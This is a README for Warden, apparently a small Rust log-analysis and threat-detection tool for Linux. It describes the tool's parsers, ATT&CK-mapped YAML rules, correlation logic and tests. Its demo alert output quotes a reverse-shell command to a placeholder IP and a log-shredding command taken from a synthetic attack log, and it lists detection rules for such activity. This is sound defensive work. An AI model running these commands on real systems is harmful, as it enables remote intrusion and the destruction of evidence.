# Warden

**A lightweight SIEM — log analysis and threat detection engine for Linux, written in Rust.**

Warden ingests common Linux log sources, normalizes them into one event
model, and evaluates every event against a library of YAML detection rules
mapped to [MITRE ATT&CK](https://attack.mitre.org/). It's a small, honest
version of what's running inside every commercial SIEM/EDR (Wazuh, Splunk
detections, CrowdStrike, Elastic Security): parse → normalize → correlate →
alert.

```
$ warden analyze sample_logs/attack_chain.log

9 rules loaded from rules — analyzing sample_logs/attack_chain.log

[08:00:16] CRITICAL T1110.001/Credential Access  SSH Login Success Following Repeated Failures: 3 matching events for '203.0.113.42' within 120s
[08:00:43] HIGH     T1548.003/Privilege Escalation  Sudo Escalation to Sensitive Binary (user=admin, command="/bin/bash -c whoami")
[08:00:47] MEDIUM   T1136.001/Persistence  New Local User Account Created (user=svc-backup)
[08:00:50] HIGH     T1098/Privilege Escalation  User Added to Privileged Group (user=svc-backup)
[08:00:55] CRITICAL T1059/Command and Control  Possible Reverse Shell Execution (command="bash -i >& /dev/tcp/203.0.113.42/4444 0>&1")
[08:01:05] CRITICAL T1070.002/Defense Evasion  Log Tampering Command Executed (command="/usr/bin/shred -u auth.log")

done — 17 lines read, 15 parsed into events, 9 alerts fired.
```

That's a full intrusion reconstructed from raw logs in one command: brute
force → successful login → privilege escalation → persistence account →
reverse shell → log cleanup.

## Why this project exists

Detection engineering is a distinct skill from "can write Rust" or "knows
Linux" — it's the intersection: you need systems programming chops to parse
untrusted, messy log formats fast and safely, Linux internals knowledge to
know *which* logs actually carry signal, and security domain knowledge to
turn raw events into something an analyst can act on without drowning in
noise. Warden is built to demonstrate all three in one place, end to end,
not as a toy.

## Features

- **Multi-source parsing** — OpenSSH (`sshd`), `sudo`, `useradd`/`usermod`,
  and normalized `auditd` EXECVE records, each converted into one common
  `Event` struct.
- **YAML detection rules**, Sigma-inspired, each mapped to a MITRE ATT&CK
  tactic/technique. Adding a rule is adding a file, not writing code.
- **Stateful correlation** — rules can require N matching events from the
  same source (IP, user, host) within a sliding time window before firing
  (e.g. "5+ failed SSH logins from one IP in 60s"), with automatic window
  reset so a sustained attack doesn't spam duplicate alerts.
- **Live tailing** (`warden watch`) — polls a log file for new lines and
  evaluates them as they arrive, including detecting the log file itself
  being truncated or wiped (a strong indicator of log tampering).
- **SQLite-backed storage** of every parsed event and fired alert, queryable
  later via `warden stats`.
- **JSON or colored console output**, so it drops into a pipeline
  (`--json | jq`) or a terminal equally well.

## Architecture

```
   raw log line
        │
        ▼
 ┌─────────────┐     each parser returns Option<Event>;
 │  parsers/*  │◄──  first match wins (sshd, sudo, useradd/
 └──────┬──────┘     usermod, auditd — see src/parsers/)
        │ Event { source, event_type, user, src_ip, command, ... }
        ▼
 ┌─────────────┐     rules/*.yaml compiled once at startup
 │ rule engine │◄──  (regex compiled, not per-event)
 └──────┬──────┘
        │  immediate match ──────────────► Alert
        │  correlated match (sliding
        │  window per rule × group key) ─► Alert once threshold crossed
        ▼
 ┌─────────────┐
 │   SQLite    │  events + alerts, for `warden stats`
 └──────┬──────┘
        ▼
   console (colored) or --json
```

Module layout:

```
src/
  event.rs          Event — the common shape every parser produces
  parsers/           one file per log source, all returning Option<Event>
    sshd.rs           auth.log / secure — Failed/Accepted/Invalid user
    sudo.rs           sudo COMMAND= lines
    useradd.rs        useradd "new user" + usermod group-add lines
    auditd.rs         normalized EXECVE exec records
    syslog_header.rs  shared RFC3164 header parser used by the above
  rules/
    rule.rs           Rule / MatchCriteria / Correlate — the YAML schema
    engine.rs         loads rules, matches events, runs the correlation
                       sliding-window logic
  alert.rs            Alert type + console/JSON rendering
  store.rs            SQLite persistence + the queries `stats` uses
  watch.rs            polling-based live tail + truncation detection
  cli.rs              clap argument definitions
  main.rs             wires it all together
rules/*.yaml          the built-in detection rule library
sample_logs/          a synthetic multi-stage attack for the demo
tests/detection_rules.rs   end-to-end tests, one per rule
```

## MITRE ATT&CK coverage (built-in rules)

| Rule ID                          | Technique                                                                 | Tactic                |
|-----------------------------------|----------------------------------------------------------------------------|------------------------|
| `ssh_bruteforce`                  | T1110 – Brute Force                                                        | Credential Access      |
| `ssh_bruteforce_then_success`     | T1110.001 – Brute Force: Password Guessing                                 | Credential Access      |
| `sudo_privesc_sensitive`          | T1548.003 – Abuse Elevation Control Mechanism: Sudo and Sudo Caching       | Privilege Escalation   |
| `privileged_group_add`            | T1098 – Account Manipulation                                               | Privilege Escalation   |
| `new_user_account`                | T1136.001 – Create Account: Local Account                                  | Persistence            |
| `reverse_shell_pattern`           | T1059 – Command and Scripting Interpreter                                  | Command and Control    |
| `base64_encoded_exec`             | T1140 – Deobfuscate/Decode Files or Information                            | Defense Evasion        |
| `log_tamper_command`              | T1070.002 – Indicator Removal: Clear Linux or Mac System Logs              | Defense Evasion        |
| `log_truncation_detected`         | T1070.002 – Indicator Removal: Clear Linux or Mac System Logs              | Defense Evasion        |

## Getting started

Requires Rust (edition 2021) and a C compiler (for bundled SQLite via
`rusqlite`'s `bundled` feature — no system SQLite needed).

```bash
git clone <your-fork-url>
cd warden
./demo.sh          # builds + runs against the included sample attack log
```

Or manually:

```bash
cargo build --release
./target/release/warden rules list
./target/release/warden analyze sample_logs/attack_chain.log
./target/release/warden stats
```

### Live mode, on a real box

```bash
sudo ./target/release/warden watch /var/log/auth.log
```

`sudo` is only needed because `/var/log/auth.log` is typically root-readable.
Point it at any log file — `journalctl -f -o short-iso >> live.log &` piped
to a file works too.

### Feeding it real auditd data

Raw `auditd` output splits one exec into multiple correlated records
(`SYSCALL` + `EXECVE`, hex-encoded arguments, joined by the `audit(...)`
message id) — reconstructing that from scratch is a solved problem owned by
`ausearch`/`auparse`. Warden consumes their normalized, single-line output
instead of re-parsing raw kernel audit records, e.g.:

```bash
ausearch -i -m EXECVE --format text   # or a JSON audispd plugin, then adapt
```

See `src/parsers/auditd.rs` for the exact expected line shape.

## Writing your own rule

Rules are YAML, loaded from `rules/` (or any directory via `--rules-dir`).
No code changes, no recompiling.

```yaml
id: my_custom_rule
name: Suspicious Cron Job Written
description: Someone edited root's crontab outside business hours.
severity: high
mitre:
  tactic: Persistence
  technique: T1053.003
  technique_name: Scheduled Task/Job - Cron

match:
  source: sudo          # optional: filter by parser source
  event_type: exec       # optional: filter by normalized event type
  command_regex: 'crontab\s+-e'   # optional: regex against the command field
  user_regex: '.*'                # optional: regex against the user field

# optional: only fire once N matching events land within a time window,
# grouped by src_ip / user / host. Omit entirely for an immediate,
# fire-every-time-it-matches rule.
correlate:
  group_by: user
  window_seconds: 3600
  threshold: 1
```

Validate it instantly:

```bash
warden rules list --rules-dir ./rules
```

## Design decisions worth asking about in an interview

- **Polling instead of inotify for `watch`.** inotify is unavailable or
  heavily restricted in many containers/sandboxes and behaves
  inconsistently on network filesystems; stat-polling is portable
  everywhere at the cost of small, bounded latency. It also gives log
  truncation detection "for free" — a shrinking file size between polls is
  itself a tamper signal that a pure inotify watch wouldn't surface as
  naturally.
- **Correlation windows reset on fire.** Without a reset, a sustained
  attack would re-cross the threshold on every single subsequent event and
  spam one alert per line. Resetting the window after firing trades a
  little bit of "time to next alert" for a lot less alert fatigue — the
  same tradeoff real SIEM correlation rules make.
- **The auditd boundary.** Deliberately not attempting to parse raw kernel
  audit records — that's `auparse`'s job, and re-implementing it badly
  would be a worse use of the time than getting the detection logic right
  on top of already-normalized data.
- **SQLite, not a home-grown log format.** Every event/alert is queryable
  with plain SQL immediately, and `bundled` means the binary has zero
  external runtime dependencies.

## Testing

```bash
cargo test
```

Eight integration tests build a real synthetic log file, run the actual
`warden` binary against it with the real bundled rules, and assert on the
JSON output — closer to a black-box product test than a unit test.

## Ideas for extending it (good next steps)

- A `nginx`/`apache` access-log parser + rules for scanning/enumeration
  (many 404s from one IP, `sqlmap`/`nikto` user-agents).
- Slack/webhook alert sink alongside console/JSON.
- A `--geoip` flag on `stats` for "impossible travel" style correlation.
- Replace the polling watcher with an optional `inotify` backend behind a
  feature flag for environments where it's known to work well, keeping
  polling as the default/fallback.

## License

MIT — see `LICENSE`.
